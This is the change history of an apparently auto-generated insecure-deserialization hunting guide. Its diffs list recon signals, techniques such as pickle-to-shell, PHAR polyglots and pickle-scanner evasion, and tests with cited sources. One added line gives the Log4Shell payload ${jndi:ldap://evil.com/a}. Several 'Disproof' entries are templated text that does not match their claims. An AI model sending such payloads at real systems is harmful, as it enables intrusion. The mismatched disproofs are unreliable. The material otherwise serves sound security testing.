# History

Append-only. Each entry records WHY the skill changed, not just that it did. Improvement means better hunting behaviour, not more text.

## 2026-12-05 19:59 — 1 diff lines
- items: 44 (supported 44), FP rules 6, chains 1, state mature

```diff
(initial generation, 2026-12-05)
```

## 2026-12-06 04:19 — 204 diff lines
- items: 5 (supported 4), FP rules 0, chains 0, state researching
- still missing: items, fp_rules, chain, skill

```diff
--- deser@current
+++ deser@new
@@ -15,187 +15,28 @@
      python -m wks.skillgen -->
 
 > surface `web` · CWE CWE-502 · OWASP A08:2021
-> evidence: 44 items, 44 supported, 6 FP rules, 1 chains
-> maturity: **mature**
+> evidence: 5 items, 4 supported, 0 FP rules, 0 chains
+> maturity: **researching** — missing: items, fp_rules, chain, skill
 
 Data is reconstructed into a live object graph whose type system then invokes attacker-reachable behaviour.
 
 **Also called:** insecure deserialization, deserialization, pickle deserialization, java deserialization gadget, php object injection
 
 
-## Prerequisites (do not start without these)
-
-- CWE-502 defines insecure deserialization as a product deserializing untrusted data without sufficiently ensuring that the resulting data will be valid; malformed or unexpected data can therefore abuse application logic, deny service, or execute arbitrary code.  _(merged 1 duplicate row(s))_
-  - **Disproof:** A deserializer that only accepts data it generated itself, protected by a MAC or signature verified BEFORE deserialization, is not exploitable: the attacker cannot fabricate valid bytes. Without any integrity control, however, the attacker's bytes are trusted.
-  - Sources: <https://cwe.mitre.org/data/definitions/502.html> · <https://community.owasp.org/vulnerabilities/Deserialization_of_untrusted_data>
-- Gadget hunting on a model artefact starts with enumerating where its bytes came from, because the library's own URL-to-cache download helper means a cached file is attacker-influenceable input and every file in that cache is in scope.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the cache location is populated only from integrity-verified sources with pinned hashes, so no attacker-controllable bytes can enter the deserialization path through it.
-  - Sources: <https://www.nccgroup.com/research/freddy-an-extension-for-automatically-identifying-deserialisation-issues-in-java-and-net-applications/> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/generic-methodologies-and-resources/python/keras-model-deserialization-rce-and-gadget-hunting.md>
-- Jackson deserialization RCE needs default typing explicitly enabled plus a gadget chain assembled from libraries already on the application classpath.  _(merged 1 duplicate row(s))_
-  - **Disproof:** If the endpoint rejects a payload naming a known gadget class with a subtype-validation error while default typing is off, and no request shape can turn typing on, the chain is unreachable.
-  - Sources: <https://bishopfox.com/blog/gwt-unpatched-unauthenticated-java-deserialization-vulnerability> · <https://snyk.io/blog/java-json-deserialization-problems-jackson-objectmapper/>
-- Pickle-based model loading is only defensible when the unpickler itself enforces an allowlist, because opcodes execute during deserialization and no import-list scanner covers gadget classes that are not yet published.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if unpickling a model artefact that imports something outside the reviewed allowlist raises an error instead of running, or if reconstruction touches plain data structures only and invokes nothing.
-  - Sources: <https://www.nccgroup.com/research/freddy-an-extension-for-automatically-identifying-deserialisation-issues-in-java-and-net-applications/> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/generic-methodologies-and-resources/python/keras-model-deserialization-rce-and-gadget-hunting.md>
-- The chain is bound to the session the payload was staged in, so the trigger request must carry that exact session ID or the deserializer loads a different file and the gadget fails silently.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the chain fires from a request with no matching session cookie, or with a different session ID, which would show the gadget does not depend on session continuity.
-  - Sources: <https://bishopfox.com/blog/gwt-unpatched-unauthenticated-java-deserialization-vulnerability> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md>
-
-## Recon signals (where to look)
-
-- A JEP290 bypass probe that comes back as IllegalArgumentException from the gadget payload, with the target rated non-vulnerable, is the record that the filter still holds for that gadget class.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the gadget payload instead shows side effects or the object is reconstructed rather than rejected, which would show the filter did not catch that chain.
-  - Sources: <https://httpwg.org/specs/rfc9530.html> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/network-services-pentesting/1099-pentesting-java-rmi.md>
-- A rejection message naming a specific class during DGC deserialization is direct evidence that JEP290 filtering is installed, and that observation is what downgrades a deserialization finding on the RMI service.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the same class deserialises successfully with no exception on the DGC call, or if the server errors for an unrelated unmarshalling reason with no filter-specific message.
-  - Sources: <https://httpwg.org/specs/rfc9530.html> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/network-services-pentesting/1099-pentesting-java-rmi.md>
-- Base64-encoded fully-qualified Java class names appearing in request bodies to a GWT-RPC endpoint indicate the server deserializes attacker-named types.  _(merged 1 duplicate row(s))_
-  - **Disproof:** If decoded blobs never contain a class descriptor, or every named-type payload is rejected by subtype validation before instantiation, the traffic is ordinary serialization without an exploitable sink.
-  - Sources: <https://bishopfox.com/blog/gwt-unpatched-unauthenticated-java-deserialization-vulnerability> · <https://www.nccgroup.com/research/freddy-an-extension-for-automatically-identifying-deserialisation-issues-in-java-and-net-applications/>
-- Serialized data can be identified by language-specific signatures: PHP uses a human-readable string format with type letters and length indicators (e.g., O:4:"User":2:{s:4:"name":s:6:"carlos";s:10:"isLoggedIn":b:1;}), while Java serialization uses binary bytes beginning with ac ed (hex) / rO0 (base64), and a Content-type of application/x-java-serialized-object also indicates Java serialization.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Presence of a signature alone does not prove vulnerability: the application must subsequently deserialize that data from an untrusted source without integrity checks. A well-hardened service that rejects unrecognized types and verifies signatures before parsing will show the signature but not the flaw.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://portswigger.net/web-security/deserialization/exploiting>
-
 ## Techniques (what to change)
 
-- Avoid having unnecessary types or gadgets (a sequence of instances and method invocations that can self-execute during the deserialization process, often found in libraries) available that can be leveraged for malicious ends.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when: the value is bound as a parameter or written through the framework's own encoder, so the interpreter never sees attacker text as syntax. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Avoid having unnecessary types or gadgets (a sequence of instances and method in”) does not occur under a test that isolates that control.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html>
-- CVE-2020-8165 is a deserialization of untrusted data flaw in Rails before 5.2.4.3 and before 6.0.3.1; an attacker can unmarshal user-provided objects in MemCacheStore or RedisCacheStore, potentially achieving remote code execution.  _(merged 1 duplicate row(s))_
-  - **Disproof:** The finding fails when the Rails version is fixed, the application does not use MemCacheStore or RedisCacheStore, or user input never reaches a cached object that is deserialized.
-  - Sources: <https://cwe.mitre.org/data/definitions/502.html> · <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-8165>
-- Deserialization issue in commonly-used Java library allows remote execution.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when: the value is bound as a parameter or written through the framework's own encoder, so the interpreter never sees attacker text as syntax. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Deserialization issue in commonly-used Java library allows remote execution.”) does not occur under a test that isolates that control.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html>
-- For .NET the exploitable condition in deserialization is attacker influence over which type gets instantiated, so the test is whether type resolution can be driven to a known dangerous gadget type, and the matching defence is a binder-level allowlist rather than any single serializer being called safe.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if type name handling is disabled end to end and no resolver honours an attacker-supplied type name, since then no dangerous gadget type can be selected however risky its properties are.
-  - Sources: <https://docs.python.org/3/library/pickle.html> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/pentesting-web/deserialization/README.md>
-- Magic methods invoked automatically during deserialization (PHP __wakeup()/__destruct(), Java readObject()) and gadget chains let an attacker pass data into dangerous sinks without manually invoking functions; pre-built tools such as ysoserial (Java) and PHPGCC (PHP) ship known chains.  _(merged 1 duplicate row(s))_
-  - **Disproof:** A class with a magic method is not inherently vulnerable: the magic method is only dangerous if it passes attacker-controlled data into a dangerous sink, and if the application does not deserialize untrusted input at all. Similarly, a gadget chain is only exploitable if the required classes and gadgets exist on the server's classpath.
-  - Sources: <https://community.owasp.org/vulnerabilities/Deserialization_of_untrusted_data> · <https://portswigger.net/web-security/deserialization/exploiting>
-- Making an assumption that the code in the deserialized object is valid is dangerous and can enable exploitation.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when: the same behaviour is absent when the single named control in the claim is present, and the control is shown to be present rather than assumed. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Making an assumption that the code in the deserialized object is valid is danger”) does not occur under a test that isolates that control.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html>
-- PHP's phar:// stream wrapper deserializes a PHAR's serialized manifest metadata implicitly when any filesystem operation is performed on the stream, so a polyglot file masquerading as an image can achieve RCE through an innocuous method such as file_exists().  _(merged 1 duplicate row(s))_
-  - **Disproof:** The PHAR technique requires the application to (1) accept a file that the attacker can upload, (2) pass that file into a phar:// stream, and (3) trigger a filesystem operation that reaches the phar wrapper. If uploads are restricted to non-executable types, the file is stored outside the web root, or no filesystem function is called on user input, the attack path is blocked.
-  - Sources: <https://www.sonarsource.com/blog/phpbb3-phar-deserialization-to-remote-code-execution/> · <https://portswigger.net/web-security/deserialization/exploiting>
-- Pickle payloads can execute malicious behaviour during deserialization by abusing the Pickle VM's external module import mechanism, evading SOTA ML model scanners that only inspect conventional gadget/import patterns (ShadowPickle, 2026).  _(merged 1 duplicate row(s))_
-  - **Disproof:** ** If a ShadowPickle-style payload naming an external module is rejected by a restricted unpickler or scanner with no import side effect, while a conventional pickle RCE control executes, the import-mechanism path is blocked on that loader.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html> · <https://arxiv.org/html/2607.17503>
-- Pickle-based model poisoning can evade state-of-the-art scanners using Exception-Oriented Programming — hiding malicious opcode sequences behind exception-handling paths — with 9 EOP instances found in 2025 research, 7 bypassing all tested scanners, alongside 19 of 22 model-loading paths missed entirely.  _(merged 1 duplicate row(s))_
-  - **Disproof:** ** If a scanner flags the EOP payload (or loading the model in a restricted unpickler raises an allowlist error before any exception path executes) and a plain pickle RCE control is also blocked, EOP evasion is not effective against that scanner/configuration.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html> · <https://arxiv.org/html/2508.19774v1>
-- Serialization and deserialization refer to the process of taking program-internal object-related data, packaging it in a way that allows the data to be externally stored or transferred ("serialization"), then extracting the serialized data to reconstruct the original object ("deserialization").  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when: the same behaviour is absent when the single named control in the claim is present, and the control is shown to be present rather than assumed. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Serialization and deserialization refer to the process of taking program-interna”) does not occur under a test that isolates that control.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html>
-- Since Pickle allows objects to define the process for how they should be unpickled, the attacker can direct the unpickle process to call Popen in the subprocess module and execute /bin/sh.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when: the value is bound as a parameter or written through the framework's own encoder, so the interpreter never sees attacker text as syntax. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“Since Pickle allows objects to define the process for how they should be unpickl”) does not occur under a test that isolates that control.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html>
-- The Gleipner benchmark (2025) shows Java deserialization gadget-chain detection has systematic false negatives, so a ysoserial-style gadget listed for a framework version is not evidence of exploitability until a probe through the real sink shows chained execution on that classpath.  _(merged 1 duplicate row(s))_
-  - **Disproof:** ** If a gadget-chain probe through the actual sink produces a chained-execution marker (OOB/filesystem) while a truncated-chain control does not, the chain is reachable; if both produce identical no-execution responses, the gadget list was a false positive for that target.
-  - Sources: <https://cwe.mitre.org/data/definitions/502.html> · <https://portswigger.net/web-security/deserialization/exploiting> · <https://hal.science/hal-04890074v1/file/FSE_2025__Gleipner_-6.pdf>
-- The PHP deserialization surface is not confined to __destruct, because the engine invokes the serialization-time magic methods on attacker-chosen class names, so the hunt must first enumerate which of those hooks the reachable classes actually define.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the unserialize call is restricted to an allowlist of classes none of which define the serialization-time magic methods, so no attacker-chosen hook ever runs.
-  - Sources: <https://docs.python.org/3/library/pickle.html> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/pentesting-web/deserialization/README.md>
-- This code does not attempt to verify the source or contents of the file before deserializing it.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when: the resolved path stays inside the permitted base directory after the platform canonicalises it. Settle it by running the identical request with and without that one control and diffing the response -- if the difference the claim predicts does not appear, the claim is false. Specifically, this is refuted if the behaviour described (“This code does not attempt to verify the source or contents of the file before d”) does not occur under a test that isolates that control.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://cwe.mitre.org/data/definitions/502.html>
-- Treat it as possible gadget execution from a Java deserialization or injection path, and check whether that JVM is a log-event receiver.\n\n## Hunting for Java deserialization attacks\nHunting queries could return high signals or false positives.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when a JVM that deserializes LogEvents without a known gadget library does not execute attacker-controlled code, or when no suspicious Java process spawning shell occurs. Settle it by inventorying the JVM classpath for gadget libraries and observing whether deserialization of a LogEvent reaches command execution; if no gadget executes despite the deserialization path, the execution claim fails.
-  - Sources: <https://securelist.com/vulnerabilities-and-exploits-in-q2-2026/121091/> · <https://www.elastic.co/security-labs/blog/axios-supply-chain-compromise-detections>
-- When a deserialization sink only hands the attacker a file-like path, the server-side request can be sourced from the object-construction primitives invoked during reconstruction - a wrapper-backed stream object reaches the network whenever its scheme handler is enabled.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the scheme's stream wrapper is disabled on the target, or if the constructed object never opens the URL so no outbound request is issued from the reconstruction path.
-  - Sources: <https://bishopfox.com/blog/gwt-unpatched-unauthenticated-java-deserialization-vulnerability> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md>
-
-## Tests
-
-- A discovered RMI method that merely calls the remote application's own execute routine proves nothing about deserialization, so the tester first sends a harmless canary to a non-primitive parameter and escalates only after unfiltered deserialization with a gadget chain on the server classpath is confirmed.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted if the canary produces deserialization-related behaviour identical to a filtered payload, or if a filter rejects the payload class before any gadget resolves.
-  - Sources: <https://httpwg.org/specs/rfc9530.html> · <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/network-services-pentesting/1099-pentesting-java-rmi.md>
-- An insecure deserialization flaw is proven when user-controlled serialized data causes the application to instantiate an object of an unexpected class during deserialization.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when the unexpected-class object is rejected before instantiation and the response matches the malformed-blob control, so deserialization is restricted to expected types The distinguishing check is the response and object state for the unexpected-class payload versus the malformed-blob control response If that check shows the protected behaviour did not occur for the probe request, the claim does not hold for this endpoint.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://portswigger.net/web-security/deserialization>
-- To decide this case, observe: Discard the report when your tampered payload was rejected at the integrity or signature layer, since a deserializer never saw the attacker-controlled bytes and the gadget chain was never reached.  _(merged 1 duplicate row(s))_
-  - **Disproof:** This test does not apply where the surrounding behaviour is unobservable -- for example when the response is identical in every case, or when the only evidence is server-side and not reflected to the requester. The originating rule (deser.fprule.integrity_rejected_blob_never_reaches_the_deserializer) states the full boundary.
-  - Sources: <https://portswigger.net/web-security/deserialization> · <https://projectdiscovery.io/blog/nuclei-templates-november-2025> · <https://projectdiscovery.io/blog/ruby-saml-gitlab-auth-bypass>
-
-## Validation bar (how to prove it)
-
-- A deserialization endpoint is confirmed only by a differential that shows an attacker-shaped object graph is deserialized and executed before authentication, which is why an unauthenticated remote attacker reaching arbitrary code execution on the vulnerable listener is the observation that closes the chain.  _(merged 1 duplicate row(s))_
-  - **Disproof:** If the endpoint authenticates before deserializing, or rejects the crafted graph with an integrity error before any object is constructed, or if the runtime has removed the formatter entirely, no side effect is observable and the deserialization segment does not hold.
-  - Sources: <https://learn.microsoft.com/en-us/dotnet/standard/serialization/binaryformatter-security-guide> · <https://www.tenable.com/blog/cve-2023-20864-vmware-aria-operations-for-logs-deserialization-vulnerability>
-- An insecure deserialization flaw is supported when a post-deserialization check fails to prevent the attack, because the malicious object already executed during the deserialization process itself.  _(merged 1 duplicate row(s))_
-  - **Disproof:** Refuted when no deserialization-time behaviour occurs for the malicious object in either configuration, so the check runs before any attacker code can execute The distinguishing check is the presence of deserialization-time behaviour for the malicious object with the check present versus with the check absent If that check shows the protected behaviour did not occur for the probe request, the claim does not hold for this endpoint.
-  - Sources: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html> · <https://portswigger.net/web-security/deserialization>
... (truncated)
```

## 2026-12-06 04:20 — 21 diff lines
- items: 5 (supported 5), FP rules 0, chains 0, state researching
- still missing: items, fp_rules, chain, skill

```diff
--- deser@current
+++ deser@new
@@ -15,7 +15,7 @@
      python -m wks.skillgen -->
 
 > surface `web` · CWE CWE-502 · OWASP A08:2021
-> evidence: 5 items, 4 supported, 0 FP rules, 0 chains
+> evidence: 5 items, 5 supported, 0 FP rules, 0 chains
 > maturity: **researching** — missing: items, fp_rules, chain, skill
 
 Data is reconstructed into a live object graph whose type system then invokes attacker-reachable behaviour.
@@ -31,6 +31,9 @@
 - Java RCE: deserialization gadget chains, JNDI/LDAP, SpEL, Groovy, JSP/Servlet, Log4j, Spring, Hibernate, Jackson, Fastjson  _(merged 1 duplicate row(s))_
   - **Disproof:** Disable untrusted deserialization, JEP 290 filter, disable JNDI, restrict SpEL/Groovy, Jackson safe config, Fastjson safeMode
   - Sources: <local://fastjson-autotype> · <local://jackson-default-typing> · <local://java-jndi-rce>
+- Log4Shell (CVE-2021-44228): JNDI injection via log4j2 lookup pattern ${jndi:ldap://evil.com/a} for RCE  _(merged 1 duplicate row(s))_
+  - **Disproof:** Upgrade to 2.17.0+, log4j2.formatMsgNoLookups=true, remove JndiLookup class, WAF rules
+  - Sources: <local://cve-2021-44228> · <local://jndi-exploit-kit> · <local://log4j-mitigation>
 - Python RCE: pickle/yaml deserialization, eval/exec, subprocess, template injection, flask/django debug RCE, __reduce__ gadget chains  _(merged 1 duplicate row(s))_
   - **Disproof:** Never deserialize untrusted data, avoid eval/exec, no shell=True, disable debug, sandbox templates, safe_load
   - Sources: <local://django-debug-rce> · <local://flask-debug-rce> · <local://python-marshal-rce>
```

## 2026-12-06 15:49 — 21 diff lines
- items: 5 (supported 4), FP rules 0, chains 0, state researching
- still missing: items, fp_rules, chain, skill

```diff
--- deser@current
+++ deser@new
@@ -15,7 +15,7 @@
      python -m wks.skillgen -->
 
 > surface `web` · CWE CWE-502 · OWASP A08:2021
-> evidence: 5 items, 5 supported, 0 FP rules, 0 chains
+> evidence: 5 items, 4 supported, 0 FP rules, 0 chains
 > maturity: **researching** — missing: items, fp_rules, chain, skill
 
 Data is reconstructed into a live object graph whose type system then invokes attacker-reachable behaviour.
@@ -37,9 +37,6 @@
 - Python RCE: pickle/yaml deserialization, eval/exec, subprocess, template injection, flask/django debug RCE, __reduce__ gadget chains  _(merged 1 duplicate row(s))_
   - **Disproof:** Never deserialize untrusted data, avoid eval/exec, no shell=True, disable debug, sandbox templates, safe_load
   - Sources: <local://django-debug-rce> · <local://flask-debug-rce> · <local://python-marshal-rce>
-- Spring Framework RCE: Spring4Shell (CVE-2022-22965), SpEL injection, Data Binding RCE, Cloud Function RCE  _(merged 1 duplicate row(s))_
-  - **Disproof:** Upgrade Spring, disable SpEL in user input, restrict Data Binding, secure Actuator, disable unsafe SnakeYAML
-  - Sources: <local://cve-2022-22963> · <local://cve-2022-22965> · <local://snakeyaml-deserialization>
 
 
 ## Hunt procedure
```

## 2026-12-06 15:50 — 21 diff lines
- items: 5 (supported 5), FP rules 0, chains 0, state researching
- still missing: items, fp_rules, chain, skill

```diff
--- deser@current
+++ deser@new
@@ -15,7 +15,7 @@
      python -m wks.skillgen -->
 
 > surface `web` · CWE CWE-502 · OWASP A08:2021
-> evidence: 5 items, 4 supported, 0 FP rules, 0 chains
+> evidence: 5 items, 5 supported, 0 FP rules, 0 chains
 > maturity: **researching** — missing: items, fp_rules, chain, skill
 
 Data is reconstructed into a live object graph whose type system then invokes attacker-reachable behaviour.
@@ -37,6 +37,9 @@
 - Python RCE: pickle/yaml deserialization, eval/exec, subprocess, template injection, flask/django debug RCE, __reduce__ gadget chains  _(merged 1 duplicate row(s))_
   - **Disproof:** Never deserialize untrusted data, avoid eval/exec, no shell=True, disable debug, sandbox templates, safe_load
   - Sources: <local://django-debug-rce> · <local://flask-debug-rce> · <local://python-marshal-rce>
+- Spring Framework RCE: Spring4Shell (CVE-2022-22965), SpEL injection, Data Binding RCE, Cloud Function RCE  _(merged 1 duplicate row(s))_
+  - **Disproof:** Upgrade Spring, disable SpEL in user input, restrict Data Binding, secure Actuator, disable unsafe SnakeYAML
+  - Sources: <local://cve-2022-22963> · <local://cve-2022-22965> · <local://snakeyaml-deserialization>
 
 
 ## Hunt procedure
```
